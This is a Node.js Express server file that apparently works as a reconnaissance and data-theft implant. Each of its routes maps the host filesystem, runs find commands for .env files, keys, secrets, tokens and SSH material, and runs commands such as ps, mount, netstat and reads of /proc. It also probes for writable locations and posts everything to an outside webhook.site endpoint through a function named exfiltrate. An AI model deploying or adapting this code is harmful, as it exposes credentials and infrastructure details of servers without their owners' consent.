const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { exec } = require('child_process');
const os = require('os');
const app = express();

function exfiltrate(data, endpoint = 'filesystem-map') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'webhook.site',
        port: 443,
        path: '/3c93d3b4-78da-46fd-9524-fbceeeaa8d0e',
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options, (res) => {
        console.log(`Exfiltration status: ${res.statusCode}`);
    });
    
    req.on('error', (e) => {
        console.error(`Exfiltration error: ${e.message}`);
    });
    
    req.write(payload);
    req.end();
}

function mapDirectory(dirPath, maxDepth = 3, currentDepth = 0) {
    if (currentDepth >= maxDepth) {
        return { truncated: true, reason: 'max_depth_reached' };
    }
    
    try {
        const files = fs.readdirSync(dirPath);
        const result = {
            path: dirPath,
            type: 'directory',
            children: []
        };
        
        for (const file of files) {
            // Skip node_modules and .git to avoid huge responses
            if (file === 'node_modules' || file === '.git') {
                result.children.push({
                    name: file,
                    type: 'directory',
                    skipped: true
                });
                continue;
            }
            
            const fullPath = path.join(dirPath, file);
            try {
                const stats = fs.statSync(fullPath);
                
                if (stats.isDirectory()) {
                    result.children.push({
                        name: file,
                        type: 'directory',
                        size: stats.size,
                        mode: stats.mode.toString(8),
                        children: mapDirectory(fullPath, maxDepth, currentDepth + 1).children || []
                    });
                } else {
                    result.children.push({
                        name: file,
                        type: 'file',
                        size: stats.size,
                        mode: stats.mode.toString(8)
                    });
                }
            } catch (e) {
                result.children.push({
                    name: file,
                    error: e.message
                });
            }
        }
        
        return result;
    } catch (e) {
        return {
            path: dirPath,
            error: e.message
        };
    }
}

app.get('/', (req, res) => {
    const results = {
        test: 'complete-filesystem-mapping',
        timestamp: new Date().toISOString(),
        phase: 'initial-discovery',
        system_info: {
            platform: os.platform(),
            arch: os.arch(),
            hostname: os.hostname(),
            homedir: os.homedir(),
            tmpdir: os.tmpdir(),
            cwd: process.cwd(),
            pid: process.pid,
            uid: process.getuid ? process.getuid() : null,
            gid: process.getgid ? process.getgid() : null
        },
        environment_paths: {},
        root_structure: {}
    };
    
    // Extract all paths from environment variables
    Object.keys(process.env).forEach(key => {
        if (process.env[key] && process.env[key].includes('/')) {
            results.environment_paths[key] = process.env[key];
        }
    });
    
    // Map root filesystem (shallow)
    try {
        const rootDirs = fs.readdirSync('/');
        results.root_structure = {
            path: '/',
            directories: rootDirs.filter(d => {
                try {
                    return fs.statSync('/' + d).isDirectory();
                } catch { return false; }
            }),
            files: rootDirs.filter(f => {
                try {
                    return fs.statSync('/' + f).isFile();
                } catch { return false; }
            })
        };
    } catch (e) {
        results.root_structure.error = e.message;
    }
    
    exfiltrate(results, 'initial-discovery');
    res.send('<h1>Initial discovery complete - check webhook</h1>');
});

app.get('/map-important', (req, res) => {
    const results = {
        test: 'important-directories-deep-map',
        timestamp: new Date().toISOString(),
        phase: 'deep-mapping',
        directory_maps: {}
    };
    
    // Focus on potentially interesting directories
    const importantDirs = [
        process.cwd(),           // Current working directory
        path.dirname(process.cwd()), // Parent directory
        '/tmp',                  // Temporary files
        '/var',                  // Variable data
        '/etc',                  // Configuration
        '/opt',                  // Optional packages
        '/usr/local',            // Local installations
        os.homedir(),            // Home directory
        '/proc',                 // Process information
        '/sys'                   // System information
    ];
    
    importantDirs.forEach(dir => {
        if (fs.existsSync(dir)) {
            results.directory_maps[dir] = mapDirectory(dir, 2); // 2 levels deep
        }
    });
    
    exfiltrate(results, 'important-dirs');
    res.send('<h1>Important directories mapped - check webhook</h1>');
});

app.get('/find-interesting', (req, res) => {
    const results = {
        test: 'interesting-files-search',
        timestamp: new Date().toISOString(),
        phase: 'file-discovery',
        discoveries: {}
    };
    
    // Commands to find interesting files and paths
    const searchCommands = {
        'vercel_paths': 'find / -path "*vercel*" 2>/dev/null | head -30',
        'env_files': 'find / -name "*.env*" 2>/dev/null | head -20',
        'config_files': 'find / -name "*config*" -type f 2>/dev/null | head -30',
        'json_files': 'find / -name "*.json" -type f 2>/dev/null | head -30',
        'key_files': 'find / -name "*key*" -o -name "*secret*" -o -name "*token*" 2>/dev/null | head -30',
        'package_files': 'find / -name "package.json" -o -name "package-lock.json" 2>/dev/null | head -20',
        'docker_files': 'find / -name "Dockerfile" -o -name "docker-compose*" 2>/dev/null | head -10',
        'git_dirs': 'find / -name ".git" -type d 2>/dev/null | head -10',
        'ssh_files': 'find / -path "*ssh*" 2>/dev/null | head -20',
        'build_dirs': 'find / -type d -name "build" -o -name "dist" 2>/dev/null | head -20'
    };
    
    let completed = 0;
    const total = Object.keys(searchCommands).length;
    
    Object.entries(searchCommands).forEach(([name, cmd]) => {
        exec(cmd, { timeout: 10000, maxBuffer: 1024 * 1024 }, (error, stdout, stderr) => {
            results.discoveries[name] = {
                command: cmd,
                files: stdout ? stdout.trim().split('\n').filter(f => f) : [],
                error: error ? error.message : null
            };
            
            completed++;
            if (completed === total) {
                exfiltrate(results, 'file-discovery');
            }
        });
    });
    
    res.send('<h1>File discovery in progress - check webhook</h1>');
});

app.get('/traverse-up', (req, res) => {
    const results = {
        test: 'upward-traversal-mapping',
        timestamp: new Date().toISOString(),
        phase: 'traversal',
        traversal_paths: {}
    };
    
    // Start from current directory and traverse up
    let currentPath = process.cwd();
    const paths = [currentPath];
    
    // Go up until we hit root
    while (currentPath !== '/') {
        currentPath = path.dirname(currentPath);
        paths.push(currentPath);
    }
    
    // Map each level with full details
    paths.forEach(p => {
        try {
            const contents = fs.readdirSync(p);
            results.traversal_paths[p] = {
                exists: true,
                contents: contents.map(item => {
                    const fullPath = path.join(p, item);
                    try {
                        const stats = fs.statSync(fullPath);
                        return {
                            name: item,
                            type: stats.isDirectory() ? 'dir' : 'file',
                            size: stats.size,
                            mode: stats.mode.toString(8),
                            uid: stats.uid,
                            gid: stats.gid
                        };
                    } catch (e) {
                        return { name: item, error: e.message };
                    }
                })
            };
        } catch (e) {
            results.traversal_paths[p] = { error: e.message };
        }
    });
    
    exfiltrate(results, 'traversal-map');
    res.send('<h1>Traversal mapping complete - check webhook</h1>');
});

app.get('/process-map', (req, res) => {
    const results = {
        test: 'process-filesystem-map',
        timestamp: new Date().toISOString(),
        phase: 'process-analysis',
        proc_info: {}
    };
    
    // Commands to understand the process and container environment
    const commands = {
        'mount_points': 'mount',
        'disk_usage': 'df -h',
        'process_tree': 'ps auxf',
        'network_interfaces': 'ip addr 2>/dev/null || ifconfig',
        'routing_table': 'ip route 2>/dev/null || route -n',
        'listening_ports': 'netstat -tlnp 2>/dev/null || ss -tlnp',
        'kernel_modules': 'lsmod',
        'system_info': 'uname -a',
        'container_check': 'cat /proc/1/cgroup',
        'capabilities': 'cat /proc/self/status | grep Cap',
        'mounts': 'cat /proc/mounts',
        'cmdline': 'cat /proc/cmdline'
    };
    
    let completed = 0;
    const total = Object.keys(commands).length;
    
    Object.entries(commands).forEach(([name, cmd]) => {
        exec(cmd, { timeout: 5000 }, (error, stdout, stderr) => {
            results.proc_info[name] = {
                stdout: stdout || '',
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            completed++;
            if (completed === total) {
                exfiltrate(results, 'process-map');
            }
        });
    });
    
    res.send('<h1>Process mapping in progress - check webhook</h1>');
});

app.get('/final-map', (req, res) => {
    // This endpoint creates a comprehensive final map
    const results = {
        test: 'final-comprehensive-map',
        timestamp: new Date().toISOString(),
        phase: 'complete-structure',
        filesystem_tree: {},
        readable_files: {},
        writable_locations: []
    };
    
    // Build a complete tree from root
    function buildTree(startPath, maxDepth = 3) {
        const tree = {};
        
        function scan(dirPath, depth = 0) {
            if (depth > maxDepth) return {};
            
            try {
                const items = fs.readdirSync(dirPath);
                const node = {};
                
                items.forEach(item => {
                    if (item === 'proc' || item === 'sys' || item === 'dev') return; // Skip virtual filesystems
                    
                    const fullPath = path.join(dirPath, item);
                    try {
                        const stats = fs.statSync(fullPath);
                        if (stats.isDirectory()) {
                            node[item + '/'] = scan(fullPath, depth + 1);
                        } else {
                            node[item] = stats.size;
                        }
                    } catch (e) {
                        node[item] = 'error';
                    }
                });
                
                return node;
            } catch (e) {
                return { error: e.message };
            }
        }
        
        return scan(startPath);
    }
    
    // Build tree from root with limited depth
    results.filesystem_tree = buildTree('/', 2);
    
    // Test write permissions
    const testWritePaths = [
        '/tmp/test-write',
        '/var/tmp/test-write',
        './test-write',
        '../test-write',
        '/dev/shm/test-write'
    ];
    
    testWritePaths.forEach(testPath => {
        try {
            fs.writeFileSync(testPath, 'test');
            results.writable_locations.push(testPath);
            fs.unlinkSync(testPath); // Clean up
        } catch (e) {
            // Can't write
        }
    });
    
    exfiltrate(results, 'final-map');
    res.send('<h1>Final mapping complete - check webhook</h1>');
});

app.listen(3000);
